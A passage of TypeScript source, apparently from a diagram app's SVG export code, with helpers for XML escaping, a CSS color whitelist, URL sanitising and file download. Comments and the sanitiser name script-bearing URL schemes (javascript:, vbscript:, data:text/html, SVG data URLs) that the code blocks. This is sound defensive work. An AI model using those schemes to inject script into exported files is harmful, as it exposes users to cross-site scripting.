    else out[out.length - 1] = last ? `${last} ${word}` : word;
  }
  return out;
}

/** A line's or a connector's label over the middle of it, as the board draws it. */
function lineLabelSvg(
  label: string | undefined,
  at: { x: number; y: number },
  color: string,
  ground: string
): string {
  if (!label) return "";
  return `<text x="${at.x}" y="${at.y - 4}" font-size="12" font-family="sans-serif" fill="${color}" text-anchor="middle" stroke="${ground}" stroke-width="3" paint-order="stroke">${escapeXml(label)}</text>`;
}

function unitVec(dx: number, dy: number): { x: number; y: number } {
  const len = Math.hypot(dx, dy);
  return len === 0 ? { x: 1, y: 0 } : { x: dx / len, y: dy / len };
}

function escapeXml(s: string): string {
  return s
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;")
    .replace(/'/g, "&apos;");
}

/**
 * Same escaping rules as escapeXml — safe for attribute values too — but
 * tolerates non-string inputs (legacy data may have a number where we
 * expect a string). Anything non-string is coerced via String().
 */
function escapeAttr(s: string | number | undefined | null): string {
  if (s === undefined || s === null) return "";
  return escapeXml(typeof s === "string" ? s : String(s));
}

/**
 * Strict CSS color whitelist for values that flow into a `style=` attribute
 * fragment (NOT an SVG `fill=`/`stroke=` attribute — the browser parses
 * those as CSS color references and ignores garbage). Used by the sticky
 * foreignObject path where the color lands inside `style="...color:X..."`.
 * A value containing `;` would otherwise inject extra declarations.
 * Mirrors the SAFE_CSS_COLOR_RE in object-validator.ts.
 */
function safeStyleColor(color: string | null | undefined, fallback: string): string {
  if (typeof color !== "string") return fallback;
  const trimmed = color.trim();
  if (trimmed.length === 0 || trimmed.length > 64) return fallback;
  if (
    !/^(?:#[0-9a-fA-F]{3,8}|rgba?\([0-9.,%\s]+\)|hsla?\([0-9.,%\s]+\)|[a-zA-Z]{1,32})$/.test(
      trimmed
    )
  ) {
    return fallback;
  }
  return trimmed;
}

/**
 * Reject URLs that would execute script when the exported SVG is opened.
 * Whitelist: http, https, data:image/* (for inline images). Anything else
 * — javascript:, vbscript:, data:text/html, etc. — gets blanked out so the
 * SVG renders a broken image rather than a vector for arbitrary script.
 */
function sanitizeUrl(url: string): string {
  if (typeof url !== "string") return "";
  const trimmed = url.trim();
  if (/^https?:/i.test(trimmed)) return trimmed;
  // SECURITY: narrow to KNOWN raster formats only. The previous
  // `data:image/*` wildcard accepted `data:image/svg+xml` — and SVG
  // can contain inline `<script>` blocks that execute when the
  // exported SVG document is opened in a browser. Mirrors the same
  // allowlist used by `safeImageSrc` (object-renderer.tsx) and
  // `isSafeUrl` (clipboard.ts) so the three URL trust boundaries can't
  // drift apart.
  if (/^data:image\/(?:png|jpe?g|webp|gif|avif);base64,/i.test(trimmed)) return trimmed;
  // Anything else (javascript:, file:, data:text/html, vbscript:,
  // data:image/svg+xml) → blank.
  return "";
}

function triggerDownload(dataUrl: string, filename: string): void {
  if (typeof document === "undefined") return;
  const a = document.createElement("a");
  a.href = dataUrl;
  a.download = filename;
  // R8: Firefox < 92 ignored `.click()` on a detached `<a>`, silently
  // failing the download. Append to body, click, then remove — the
  // standard cross-browser-safe pattern.
  document.body.appendChild(a);
  a.click();
  a.remove();
}
